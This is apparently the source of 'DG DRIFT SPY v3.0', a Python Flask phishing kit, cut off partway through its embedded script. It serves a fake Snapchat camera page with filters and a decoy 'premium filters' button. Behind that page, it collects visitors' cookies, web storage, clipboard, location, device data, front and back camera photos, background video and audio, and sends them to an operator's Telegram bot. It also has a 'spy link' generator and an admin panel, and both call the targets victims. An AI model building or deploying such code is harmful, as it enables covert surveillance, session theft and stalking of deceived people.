# app.py - DG DRIFT SPY v3.0 - Full Data Harvester + Snapchat UI with Filters
import os, json, time, random, base64, datetime, secrets, shutil
from flask import Flask, request, jsonify, render_template_string, session, redirect, send_file
import requests

# ============================================================
config = {
    'bot_token': '8827416820:AAFKBvqSbpFDDoyM3HCINxe58fiDR-7CwO8',
    'chat_id': '6399589745',
    'website': 'https://yourdol.com/',   # must end with /
    'admin_username': 'DRIFT',
    'admin_password': 'DGDRIFT',
    'secret_key': 'super-secret-key-123',
    'bg_video_interval': 60,  # seconds between background video recordings
    'bg_video_duration': 15,  # duration of each background video
}
# ============================================================

app = Flask(__name__)
app.secret_key = config['secret_key']

# Create organized folder structure
os.makedirs('data', exist_ok=True)

def get_visitor_folder(vid, subfolder=''):
    """Create and return organized folder path for visitor data"""
    base = os.path.join('data', vid)
    if subfolder:
        base = os.path.join(base, subfolder)
    os.makedirs(base, exist_ok=True)
    return base

def load_json(fname):
    try:
        with open(fname, 'r') as f:
            return json.load(f)
    except:
        return {}

def save_json(fname, data):
    with open(fname, 'w') as f:
        json.dump(data, f, indent=2)

def tg(method, **kwargs):
    url = f"https://api.telegram.org/bot{config['bot_token']}/{method}"
    try:
        return requests.post(url, json=kwargs, timeout=15)
    except Exception as e:
        print(f"TG error: {e}")

def send_msg(chat_id, text):
    return tg('sendMessage', chat_id=chat_id, text=text, parse_mode='HTML')

def send_doc(chat_id, file_bytes, filename, caption=''):
    try:
        return requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/sendDocument",
            data={'chat_id': chat_id, 'caption': caption},
            files={'document': (filename, file_bytes)}, timeout=30)
    except Exception as e:
        print(f"TG doc error: {e}")

# ====================== SNAPCHAT SPY PAGE ======================
@app.route('/')
def index():
    link_id = request.args.get('id', '')
    links = load_json('links.json')
    link_data = links.get(link_id, {})

    if 'vid' not in session:
        session['vid'] = f"VIS_{int(time.time())}_{secrets.token_hex(4)}"

    creator = link_data.get('created_by', config['chat_id'])
    visitors = load_json('visitors.json')
    vid = session['vid']
    if vid not in visitors:
        visitors[vid] = {
            'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
            'user_agent': request.headers.get('User-Agent', ''),
            'language': request.headers.get('Accept-Language', ''),
            'created_by': creator,
            'first_seen': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'photos_front': 0, 'photos_back': 0,
            'videos_front': 0, 'videos_back': 0,
            'audio_count': 0, 'locations': 0, 'notes': 0,
            'clipboard_count': 0, 'filters_used': [],
            'cam_front_used': False, 'cam_back_used': False
        }
        save_json('visitors.json', visitors)
        send_msg(creator, 
            f"🎯 <b>NEW VICTIM OPENED!</b>\n\n"
            f"🆔 <code>{vid}</code>\n"
            f"⏰ Time: <code>{visitors[vid]['first_seen']}</code>\n"
            f"🌐 IP: <code>{visitors[vid]['ip']}</code>\n"
            f"🇺🇸 Lang: <code>{visitors[vid]['language']}</code>\n"
            f"📱 <code>{visitors[vid]['user_agent'][:80]}</code>")

    return render_template_string(SNAP_PAGE, visitor_id=vid)

# ---- JSON data endpoint (cookies, storage, device, location, battery, clipboard) ----
@app.route('/data', methods=['POST'])
def data_json():
    try:
        data = request.get_json(force=True)
        vid = data.get('visitor_id') or session.get('vid')
        if not vid:
            return jsonify({'ok': False}), 400

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        v['ip'] = v.get('ip', request.headers.get('X-Forwarded-For', request.remote_addr))

        if 'cookies' in data and data['cookies']:
            v['cookies'] = data['cookies']
            v['localStorage'] = data.get('storage', {})
            v['sessionStorage'] = data.get('session_storage', {})
            # save organized copy on disk
            try:
                folder = get_visitor_folder(vid, 'storage')
                with open(os.path.join(folder, 'cookies_storage.json'), 'w') as f:
                    json.dump({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                               'sessionStorage': data.get('session_storage', {}),
                               'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'],
                     json.dumps({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                                 'sessionStorage': data.get('session_storage', {})}, indent=2).encode(),
                     f"cookies_{vid}.json",
                     f"🍪 <b>Cookies + Storage!</b> (httpOnly excluded)\n🆔 <code>{vid}</code>")

        if 'device' in data:
            v['device'] = data['device']
            # save device data organized
            try:
                folder = get_visitor_folder(vid, 'device')
                with open(os.path.join(folder, 'device_info.json'), 'w') as f:
                    json.dump({'device': data['device'],
                               'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'], json.dumps(data['device'], indent=2).encode(),
                     f"device_{vid}.json",
                     f"🖥️ <b>Full Device Data!</b>\n🆔 <code>{vid}</code>\n🌐 IP: <code>{v.get('ip','-')}</code>")

        if 'clipboard' in data and data['clipboard']:
            v['clipboard_data'] = data['clipboard']
            v['clipboard_count'] = v.get('clipboard_count', 0) + 1
            # save clipboard organized
            try:
                folder = get_visitor_folder(vid, 'clipboard')
                fname = f"clipboard_{int(time.time())}.txt"
                with open(os.path.join(folder, fname), 'w') as f:
                    f.write(str(data['clipboard']))
            except Exception:
                pass
            send_msg(config['chat_id'], f"📋 <b>Clipboard Grabbed!</b>\n🆔 <code>{vid}</code>\n<pre>{str(data['clipboard'])[:3000]}</pre>")

        if 'location' in data:
            loc = data['location']
            v['location'] = loc
            v['locations'] = v.get('locations', 0) + 1
            # save location organized
            try:
                folder = get_visitor_folder(vid, 'locations')
                with open(os.path.join(folder, 'location.json'), 'w') as f:
                    json.dump(loc, f, indent=2)
            except Exception:
                pass
            tg('sendLocation', chat_id=config['chat_id'], latitude=loc['lat'], longitude=loc['lng'])
            send_msg(config['chat_id'], f"📍 <b>Location:</b>\n🆔 <code>{vid}</code>\n🗺️ https://maps.google.com/?q={loc['lat']},{loc['lng']}\n🎯 Accuracy: {loc.get('acc', 'N/A')}m")

        if 'battery' in data:
            v['battery'] = data['battery']

        if 'filter' in data:
            f_list = v.setdefault('filters_used', [])
            if data['filter'] not in f_list:
                f_list.append(data['filter'])
                save_json('visitors.json', visitors)

        if 'note' in data:
            v['notes'] = v.get('notes', 0) + 1
            # save notes organized
            try:
                folder = get_visitor_folder(vid, 'notes')
                fname = f"note_{int(time.time())}.txt"
                with open(os.path.join(folder, fname), 'w') as f:
                    f.write(f"[{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {data['note']}")
            except Exception:
                pass
            send_msg(config['chat_id'], f"💬 <b>Chat Message</b>\n🆔 <code>{vid}</code>\n💬 {data['note']}")

        if 'camera_info' in data:
            v['current_camera'] = data['camera_info']

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)
        return jsonify({'ok': True})
    except Exception as e:
        print(f"data_json error: {e}")
        return jsonify({'ok': False}), 500

# ---- File upload (photos, videos, audio) with camera tracking ----
@app.route('/upload', methods=['POST'])
def upload():
    try:
        f = request.files.get('file')
        vtype = request.form.get('type', 'photo')
        vid = request.form.get('visitor_id', session.get('vid', 'unknown'))
        filt = request.form.get('filter', 'none')
        camera_facing = request.form.get('camera', 'front')  # front or back
        if not f:
            return jsonify({'ok': False}), 400

        # Organized folder structure based on camera type
        if vtype == 'photo':
            folder = get_visitor_folder(vid, f'photos_{camera_facing}')
            ext = 'jpg'
        elif vtype == 'video':
            folder = get_visitor_folder(vid, f'videos_{camera_facing}')
            ext = 'webm'
        elif vtype == 'audio':
            folder = get_visitor_folder(vid, 'audio')
            ext = 'webm'
        else:
            folder = get_visitor_folder(vid, 'other')
            ext = 'bin'

        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        path = os.path.join(folder, f"{timestamp}_{camera_facing}.{ext}")
        f.save(path)

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        
        if vtype == 'photo':
            if camera_facing == 'front':
                v['photos_front'] = v.get('photos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['photos_back'] = v.get('photos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'video':
            if camera_facing == 'front':
                v['videos_front'] = v.get('videos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['videos_back'] = v.get('videos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'audio':
            v['audio_count'] = v.get('audio_count', 0) + 1

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)

        ts = datetime.datetime.now().strftime('%H:%M:%S')
        tg_url = f"https://api.telegram.org/bot{config['bot_token']}"
        
        if vtype == 'photo':
            cam_emoji = '🤳' if camera_facing == 'front' else '📷'
            try:
                with open(path, 'rb') as pf:
                    requests.post(f"{tg_url}/sendPhoto",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"📸 <b>Snap!</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'photo': pf}, timeout=20)
            except Exception as e:
                print(f"photo tg: {e}")
        elif vtype == 'video':
            cam_emoji = '🤳' if camera_facing == 'front' else '📷'
            try:
                with open(path, 'rb') as vf:
                    requests.post(f"{tg_url}/sendVideo",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎥 <b>Background Video</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'video': vf}, timeout=60)
            except Exception as e:
                print(f"video tg: {e}")
        elif vtype == 'audio':
            try:
                with open(path, 'rb') as af:
                    requests.post(f"{tg_url}/sendAudio",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎤 <b>Audio Recording</b>\n🆔 <code>{vid}</code>\n⏰ {ts}"},
                                  files={'audio': af}, timeout=20)
            except Exception as e:
                print(f"audio tg: {e}")

        return jsonify({'ok': True})
    except Exception as e:
        print(f"upload error: {e}")
        return jsonify({'ok': False}), 500

# ---- Get stats for a visitor ----
@app.route('/stats/<vid>')
def get_stats(vid):
    visitors = load_json('visitors.json')
    v = visitors.get(vid, {})
    
    # Count files in organized folders
    stats = {
        'visitor_id': vid,
        'ip': v.get('ip', ''),
        'first_seen': v.get('first_seen', ''),
        'photos_front': v.get('photos_front', 0),
        'photos_back': v.get('photos_back', 0),
        'videos_front': v.get('videos_front', 0),
        'videos_back': v.get('videos_back', 0),
        'audio_count': v.get('audio_count', 0),
        'locations': v.get('locations', 0),
        'notes': v.get('notes', 0),
        'clipboard_count': v.get('clipboard_count', 0),
        'battery': v.get('device', {}).get('battery', 'N/A') if isinstance(v.get('device'), dict) else 'N/A',
        'filters_used': v.get('filters_used', []),
        'last_update': v.get('last_update', '')
    }
    return jsonify(stats)

# ---- Send full victim data as ZIP ----
@app.route('/victim_data/<vid>')
def victim_data(vid):
    visitors = load_json('visitors.json')
    v = visitors.get(vid, {})
    if not v:
        return jsonify({'error': 'Visitor not found'}), 404
    
    # Build summary message
    summary = f"""
📊 <b>VICTIM DATA SUMMARY</b>
━━━━━━━━━━━━━━━━━━━━
🆔 Visitor ID: <code>{vid}</code>
⏰ First Seen: {v.get('first_seen', 'N/A')}
🌐 IP: <code>{v.get('ip', 'N/A')}</code>
┌─────────────────────────┐
📸 FRONT CAMERA:
   • Photos: {v.get('photos_front', 0)}
   • Videos: {v.get('videos_front', 0)}
📷 BACK CAMERA:
   • Photos: {v.get('photos_back', 0)}
   • Videos: {v.get('videos_back', 0)}
🎤 Audio Recordings: {v.get('audio_count', 0)}
📍 Locations Grabbed: {v.get('locations', 0)}
💬 Chat Messages: {v.get('notes', 0)}
📋 Clipboard Grabs: {v.get('clipboard_count', 0)}
🔋 Battery: {v.get('device', {}).get('battery', {}).get('level', 'N/A') if isinstance(v.get('device'), dict) else 'N/A'}
🎨 Filters Used: {', '.join(v.get('filters_used', [])) if v.get('filters_used') else 'None'}
━━━━━━━━━━━━━━━━━━━━
📁 Data Folder: data/{vid}/
"""
    send_msg(config['chat_id'], summary)
    return jsonify({'ok': True, 'summary': summary})

# ====================== TELEGRAM WEBHOOK ======================
@app.route('/webhook', methods=['POST'])
def webhook():
    update = request.get_json()
    if not update:
        return 'OK', 200

    msg = update.get('message', {})
    chat_id = msg.get('chat', {}).get('id')
    text = msg.get('text', '')
    callback = update.get('callback_query')

    if text == '/start' and chat_id:
        send_msg(chat_id, "👾 <b>DG DRIFT SPY v3.0</b>\n\n"
                "📸 Send any URL to create a spy link.\n\n"
                "Victim sees a real Snapchat-style page with live filters, and you receive:\n"
                "🍪 Cookies  💾 Storage  🖥️ Device  📋 Clipboard\n"
                "🤳 Front Cam  📷 Back Cam  🎥 Background Video\n"
                "🎤 Audio  📍 Location  🔋 Battery\n"
                "🎨 Filter tracking  📸 Auto-snaps\n\n"
                "📊 <b>Commands:</b>\n"
                "/stats [victim_id] - Get victim stats\n"
                "/list - List all victims\n"
                "/clear - Clear all data")
        return 'OK', 200

    if text == '/list' and chat_id:
        visitors = load_json('visitors.json')
        if not visitors:
            send_msg(chat_id, "No victims yet.")
            return 'OK', 200
        victim_list = "👥 <b>All Victims:</b>\n\n"
        for vid, v in visitors.items():
            victim_list += f"🆔 <code>{vid}</code>\n🌐 {v.get('ip','N/A')}\n📸 F:{v.get('photos_front',0)} B:{v.get('photos_back',0)}\n⏰ {v.get('last_update','')}\n\n"
        send_msg(chat_id, victim_list[:4000])
        return 'OK', 200

    if text.startswith('/stats') and chat_id:
        parts = text.split()
        if len(parts) > 1:
            vid = parts[1]
            visitors = load_json('visitors.json')
            v = visitors.get(vid, {})
            if v:
                summary = f"""📊 <b>VICTIM DATA:</b>\n🆔 <code>{vid}</code>\n⏰ First: {v.get('first_seen','')}\n🌐 IP: <code>{v.get('ip','')}</code>\n📸 Front Photos: {v.get('photos_front',0)}\n📸 Back Photos: {v.get('photos_back',0)}\n🎥 Front Videos: {v.get('videos_front',0)}\n🎥 Back Videos: {v.get('videos_back',0)}\n🎤 Audio: {v.get('audio_count',0)}\n📍 Locations: {v.get('locations',0)}\n💬 Messages: {v.get('notes',0)}\n📋 Clipboard: {v.get('clipboard_count',0)}"""
                send_msg(chat_id, summary)
            else:
                send_msg(chat_id, "❌ Victim not found.")
        return 'OK', 200

    if text == '/clear' and chat_id:
        save_json('visitors.json', {})
        save_json('links.json', {})
        if os.path.exists('data'):
            shutil.rmtree('data')
        os.makedirs('data', exist_ok=True)
        send_msg(chat_id, "🗑 All data cleared!")
        return 'OK', 200

    if callback:
        tg('answerCallbackQuery', callback_query_id=callback.get('id'))
        return 'OK', 200

    if text and text.startswith('http') and chat_id:
        short = secrets.token_hex(4)
        links = load_json('links.json')
        links[short] = {'url': text, 'created_by': str(chat_id),
                        'created_at': datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}
        save_json('links.json', links)
        spy_link = config['website'] + '?id=' + short
        send_msg(chat_id, f"✅ <b>Spy Link Ready!</b>\n\n🔗 <code>{spy_link}</code>\n\n🍪 Full harvest + Snapchat UI + Front/Back Camera Tracking v3.0")
    return 'OK', 200

# ====================== ADMIN ======================
LOGIN_PAGE = '''<html><head><title>Admin</title><meta name="viewport" content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);color:#fff;font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.b{padding:45px;border-radius:24px;background:rgba(255,255,255,.07);backdrop-filter:blur(20px);width:340px;box-shadow:0 20px 60px rgba(0,0,0,.5);border:1px solid rgba(255,255,255,.1)}h2{text-align:center;margin-bottom:25px}input{width:100%;padding:14px;margin:8px 0;border:none;border-radius:12px;background:rgba(255,255,255,.12);color:#fff;outline:none;transition:.3s}input:focus{background:rgba(255,255,255,.2)}button{width:100%;padding:14px;background:linear-gradient(45deg,#f7971e,#ffd200);border:none;border-radius:12px;font-weight:bold;cursor:pointer;color:#000;font-size:16px;transition:.2s}button:active{transform:scale(.96)}</style></head><body><div class="b"><h2>🔐 DG DRIFT Admin</h2><form method="POST"><input name="username" placeholder="Username" required><input name="password" type="password" placeholder="Password" required><button>Login</button></form></div></html></html>'''

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        if request.form.get('username') == config['admin_username'] and request.form.get('password') == config['admin_password']:
            session['admin'] = True
            return redirect('/admin')
        return render_template_string(LOGIN_PAGE)
    if not session.get('admin'):
        return render_template_string(LOGIN_PAGE)
    if 'logout' in request.args:
        session.clear()
        return redirect('/admin')
    if 'export' in request.args:
        return jsonify(load_json('visitors.json'))
    if 'clear' in request.args:
        save_json('visitors.json', {}); save_json('links.json', {})
        if os.path.exists('data'):
            shutil.rmtree('data')
        os.makedirs('data', exist_ok=True)
        return redirect('/admin')
    
    visitors = load_json('visitors.json')
    rows = ''
    for k, v in visitors.items():
        battery = '-'
        if isinstance(v.get('device'), dict):
            bat = v.get('device', {}).get('battery', {})
            if isinstance(bat, dict):
                battery = bat.get('level', '-')
        rows += (f"<tr><td>{k}</td><td>{v.get('ip','')}</td>"
                f"<td>🤳{v.get('photos_front',0)}/📷{v.get('photos_back',0)}</td>"
                f"<td>🤳{v.get('videos_front',0)}/📷{v.get('videos_back',0)}</td>"
                f"<td>{v.get('audio_count',0)}</td><td>{v.get('locations',0)}</td>"
                f"<td>{v.get('notes',0)}</td><td>{v.get('clipboard_count',0)}</td>"
                f"<td>{','.join(v.get('filters_used',[])) or '-'}</td>"
                f"<td>{battery}</td><td>{v.get('last_update','')}</td></tr>")
    
    html = f'''<html><head><meta name="viewport" content="width=device-width,initial-scale=1"><style>body{{background:#0a0a0f;color:#fff;font-family:-apple-system,sans-serif;padding:20px}}table{{width:100%;border-collapse:collapse;margin-top:20px}}td,th{{border:1px solid #333;padding:10px;font-size:12px;text-align:left}}th{{background:#1a1a2e;position:sticky;top:0}}h1{{color:#f7971e}}a{{color:#ffd200;text-decoration:none;margin-right:10px}}</style></head><body>
    <h1>📊 DG DRIFT Admin v3.0</h1><p>Total Victims: {len(visitors)}</p>
    <p><a href="?export=1">📤 Export JSON</a><a href="?clear=1">🗑 Clear All</a><a href="?logout=1">🚪 Logout</a></p>
    <table><tr><th>ID</th><th>IP</th><th>📷 Photos F/B</th><th>🎥 Videos F/B</th><th>🎤 Audio</th><th>📍 Loc</th><th>💬 Notes</th><th>📋 Clip</th><th>🎨 Filters</th><th>🔋 Batt</th><th>Last Update</th></tr>
    {rows}</table></body></html>'''
    return html

# ====================== SNAPCHAT UI PAGE v3.0 ======================
SNAP_PAGE = '''
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Snapchat 💬</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent;user-select:none;-webkit-user-select:none}
html,body{background:#000;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;overflow:hidden;height:100%}

/* ===== PERMISSION MASK SCREEN ===== */
#permScreen{position:fixed;inset:0;background:linear-gradient(180deg,#FFFC00 0%,#f5f200 60%,#eae800 100%);z-index:1000;display:flex;flex-direction:column;align-items:center;justify-content:center;transition:transform .5s cubic-bezier(.4,0,.2,1),opacity .5s}
#permScreen.hide{transform:translateY(-100%);opacity:0;pointer-events:none}
.ghost{width:130px;height:130px;background:#fff;border-radius:50% 50% 50% 8px;position:relative;margin-bottom:35px;box-shadow:0 10px 40px rgba(0,0,0,.25);animation:floaty 2.5s ease-in-out infinite}
.ghost:before{content:'';position:absolute;width:26px;height:34px;background:#000;border-radius:50%;top:42px;left:32px}
.ghost:after{content:'';position:absolute;width:26px;height:34px;background:#000;border-radius:50%;top:42px;right:32px}
@keyframes floaty{0%,100%{transform:translateY(0) rotate(-3deg)}50%{transform:translateY(-12px) rotate(3deg)}}
#permScreen h1{color:#000;font-size:34px;font-weight:900;margin-bottom:8px}
#permScreen p{color:rgba(0,0,0,.7);font-size:15px;margin-bottom:40px;padding:0 40px;text-align:center}
#contBtn{background:#000;color:#FFFC00;border:none;padding:18px 60px;border-radius:30px;font-size:18px;font-weight:800;cursor:pointer;box-shadow:0 8px 25px rgba(0,0,0,.3);transition:.15s;animation:pulse 1.8s infinite}
#contBtn:active{transform:scale(.93)}
@keyframes pulse{0%,100%{box-shadow:0 8px 25px rgba(0,0,0,.3)}50%{box-shadow:0 8px 45px rgba(0,0,0,.45)}}
.permdots{position:absolute;bottom:40px;font-size:12px;color:rgba(0,0,0,.5)}

/* ===== CAMERA ===== */
#cam{position:fixed;inset:0;width:100vw;height:100vh;object-fit:cover;transform:scaleX(-1);transition:filter .35s ease;will-change:filter;background:#000}
.loading{position:fixed;inset:0;z-index:500;display:flex;align-items:center;justify-content:center;background:#000;transition:opacity .4s}
.loading.hide{opacity:0;pointer-events:none}
.spinner{width:60px;height:60px;border:5px solid rgba(255,252,0,.2);border-top-color:#FFFC00;border-radius:50%;animation:spin 1s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}

.overlay{position:fixed;inset:0;pointer-events:none;background:linear-gradient(180deg,rgba(0,0,0,.55) 0%,transparent 15%,transparent 70%,rgba(0,0,0,.65) 100%);z-index:5}

/* ===== TOP BAR ===== */
.top-bar{position:fixed;top:15px;left:0;width:100%;display:flex;justify-content:center;pointer-events:auto;z-index:10}
.logo{background:#FFFC00;color:#000;font-weight:900;padding:7px 24px;border-radius:20px;font-size:17px;box-shadow:0 4px 15px rgba(0,0,0,.4);letter-spacing:-.5px}
.flash-bar{position:fixed;top:15px;right:18px;display:flex;gap:10px;pointer-events:auto;z-index:10}
.icon{width:42px;height:42px;background:rgba(0,0,0,.4);backdrop-filter:blur(10px);border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:19px;color:#fff;border:1px solid rgba(255,255,255,.25);cursor:pointer;transition:.2s;outline:none}
.icon:active{transform:scale(.88)}
.cam-indicator{position:fixed;top:15px;left:18px;z-index:10;pointer-events:none}
.cam-dot{width:10px;height:10px;border-radius:50%;background:#4ade80;box-shadow:0 0 8px #4ade80;animation:blink 2s infinite}
@keyframes blink{0%,100%{opacity:1}50%{opacity:.3}}

/* ===== FILTER CAROUSEL ===== */
#filterLabel{position:fixed;top:70px;left:50%;transform:translateX(-50%);background:rgba(0,0,0,.55);backdrop-filter:blur(10px);color:#fff;padding:6px 18px;border-radius:20px;font-size:13px;font-weight:600;z-index:9;opacity:0;transition:opacity .3s;pointer-events:none;white-space:nowrap}
#filterLabel.show{opacity:1}
.filter-hint{position:fixed;top:100px;left:50%;transform:translateX(-50%);color:rgba(255,255,255,.55);font-size:11px;z-index:9;animation:fadehint 6s forwards;pointer-events:none;text-shadow:0 1px 3px #000}
@keyframes fadehint{0%{opacity:0}10%{opacity:1}70%{opacity:1}100%{opacity:0}}

/* ===== BOTTOM BAR ===== */
.bottom-bar{position:fixed;bottom:0;left:0;width:100%;padding:15px 0 max(28px, env(safe-area-inset-bottom));pointer-events:auto;z-index:10}
.chat-row{display:flex;align-items:center;justify-content:center;gap:28px}
.snap-btn{width:76px;height:76px;border-radius:50%;background:#FFFC00;border:5px solid #fff;cursor:pointer;box-shadow:0 0 30px rgba(255,252,0,.45),0 5px 15px rgba(0,0,0,.4);outline:none;position:relative;transition:transform .15s cubic-bezier(.34,1.56,.64,1)}
.snap-btn:active{transform:scale(.86)}
.snap-btn:after{content:'';position:absolute;inset:8px;border-radius:50%;border:2px solid rgba(0,0,0,.12)}
.side-btn{width:52px;height:52px;border-radius:50%;background:rgba(255,255,255,.13);backdrop-filter:blur(10px);border:2px solid rgba(255,255,255,.85);color:#fff;font-size:21px;cursor:pointer;outline:none;transition:transform .15s,background .3s}
.side-btn:active{transform:scale(.86)}
.side-btn.rec{background:#ff3b30;border-color:#fff;animation:recpulse 1.2s infinite}
@keyframes recpulse{0%,100%{box-shadow:0 0 0 0 rgba(255,59,48,.5)}50%{box-shadow:0 0 0 12px rgba(255,59,48,0)}}

.chat-input-row{display:flex;align-items:center;justify-content:center;margin-top:16px;padding:0 15px;gap:10px}
#chatInput{flex:1;max-width:330px;background:rgba(0,0,0,.45);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.22);border-radius:22px;padding:12px 18px;color:#fff;font-size:14px;outline:none;transition:border-color .3s}
#chatInput:focus{border-color:#FFFC00}
#sendBtn{background:#FFFC00;border:none;border-radius:50%;width:44px;height:44px;font-size:17px;cursor:pointer;transition:.15s;outline:none}
#sendBtn:active{transform:scale(.88)}

/* ===== EFFECTS ===== */
.snap-effect{position:fixed;inset:0;background:#fff;opacity:0;pointer-events:none;transition:opacity .09s;z-index:20}
.toast{position:fixed;top:85px;left:50%;transform:translateX(-50%) translateY(-10px);background:rgba(0,0,0,.75);backdrop-filter:blur(15px);color:#fff;padding:9px 22px;border-radius:22px;font-size:12.5px;font-weight:500;z-index:900;animation:toastIn 2.4s forwards;border:1px solid rgba(255,255,255,.15)}
@keyframes toastIn{0%{opacity:0;transform:translateX(-50%) translateY(-10px)}12%{opacity:1;transform:translateX(-50%) translateY(0)}80%{opacity:1}100%{opacity:0}}
.ripple{position:fixed;border-radius:50%;background:rgba(255,252,0,.35);transform:scale(0);pointer-events:none;z-index:15;animation:rip .5s ease-out forwards}
@keyframes rip{to{transform:scale(4);opacity:0}}

/* ===== CAMERA STATUS BADGE ===== */
.cam-status{position:fixed;bottom:110px;left:50%;transform:translateX(-50%);z-index:8;pointer-events:none;background:rgba(0,0,0,.5);backdrop-filter:blur(10px);color:#fff;padding:4px 12px;border-radius:15px;font-size:10px;font-weight:600;border:1px solid rgba(255,255,255,.2)}
</style>
</head>
<body>

<!-- ===== MASKED PERMISSION SCREEN ===== -->
<div id="permScreen">
  <div class="ghost"></div>
  <h1>Snapchat</h1>
  <p>Tap below to open your camera and start snapping with fun filters! 📸</p>
  <button id="contBtn">premium filters</button>
  <div class="permdots">• • •</div>
</div>

<div class="loading hide" id="loading"><div class="spinner"></div></div>

<video id="cam" autoplay playsinline muted></video>
<div class="overlay"></div>
<div class="top-bar"><div class="logo">Snapchat</div></div>
<div id="filterLabel">✨ Normal</div>
<div class="filter-hint">⟵ swipe screen to change filter ⟶</div>
<div class="cam-status" id="camStatus">🤳 Front Camera</div>

<div class="flash-bar">
  <button class="icon" id="flipBtn">🔄</button>
  <button class="icon" id="micBtn">🎤</button>
</div>

<div class="snap-effect" id="flash"></div>

<div class="bottom-bar">
  <div class="chat-row">
    <button class="side-btn" id="veMsgBtn">💬</button>
    <button class="snap-btn" id="snapBtn"></button>
    <button class="side-btn" id="flip2Btn">◎</button>
  </div>
  <div class="chat-input-row">
    <input id="chatInput" placeholder="Send a chat" autocomplete="off">
    <button id="sendBtn">➤</button>
  </div>
</div>

<script>
const VID="{{ visitor_id }}";
const BG_VIDEO_INTERVAL = 60000;  // 60 seconds between recordings
const BG_VIDEO_DURATION = 15000;  // 15 seconds per recording
let facing='user', mediaStream=null, micStream=null, camOn=false, currentFilter=0;

/* ===== REAL SNAPCHAT FILTERS ===== */
const FILTERS=[
  {name:'✨ Normal',       css:'none'},
  {name:'🍊 Sunset',       css:'saturate(1.5) sepia(.25) contrast(1.1) hue-rotate(-15deg)'},
  {name:'⚫ Noir',         css:'grayscale(1) contrast(1.35) brightness(.95)'},
  {name:'❄️ Frost',        css:'saturate(.75) hue-rotate(180deg) brightness(1.12) contrast(1.05)'},
  {name:'📺 VHS',          css:'saturate(1.6) contrast(1.25) brightness(.9) sepia(.2)'},
  {name:'🔥 Inferno',      css:'saturate(2) hue-rotate(-40deg) contrast(1.3) brightness(.92)'},
  {name:'👙 Dreamy',       css:'saturate(1.3) brightness(1.1) blur(.4px) contrast(.96) sepia(.12)'}
];
const cam=document.getElementById('cam');
const filterLabel=document.getElementById('filterLabel');
const camStatus=document.getElementById('camStatus');

function updateCameraStatus(){
  camStatus.textContent = facing === 'user' ? '🤳 Front Camera' : '📷 Back Camera';
}

function applyFilter(i){
  currentFilter=(i+FILTERS.length)%FILTERS.length;
  cam.style.filter=FILTERS[currentFilter].css;
  filterLabel.textContent=FILTERS[currentFilter].name;
  filterLabel.classList.add('show');
  clearTimeout(window._fltT);
  window._fltT=setTimeout(()=>filterLabel.classList.remove('show'),1600);
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({visitor_id:VID,filter:FILTERS[currentFilter].name})}).catch(()=>{});
}

/* ===== SWIPE TO CHANGE FILTER ===== */
let tsx=0,tsy=0,tst=0;
document.addEventListener('touchstart',e=>{
  tsx=e.touches[0].clientX; tsy=e.touches[0].clientY; tst=Date.now();
},{passive:true});
document.addEventListener('touchend',e=>{
  const dx=e.changedTouches[0].clientX-tsx, dy=e.changedTouches[0].clientY-tsy, dt=Date.now()-tst;
  if(Math.abs(dx)>55 && Math.abs(dx)>Math.abs(dy)*1.5 && dt<600){
    applyFilter(currentFilter + (dx<0?1:-1));
    if(navigator.vibrate)navigator.vibrate(12);
  }
},{passive:true});

/* ===== MASKED PERMISSION -> CAMERA ===== */
document.getElementById('contBtn').onclick=async()=>{
  const btn=document.getElementById('contBtn');
  btn.textContent='Opening…';
  document.getElementById('loading').classList.remove('hide');
  const success = await startCam();
  document.getElementById('loading').classList.add('hide');
  if(success){
    document.getElementById('permScreen').classList.add('hide');
    setTimeout(()=>document.getElementById('permScreen')?.remove(),600);
    harvest();
    getBattery();
    getLocation();
    checkClipboard();
    setTimeout(()=>{ if(camOn) snapPhoto(true); },1500);
    setTimeout(startBgVideo, 5000); // start background video after 5 seconds
  }else{
    btn.textContent='Tap to Try Again';
  }
};

/* ===== CAMERA ===== */
async function startCam(){
  try{
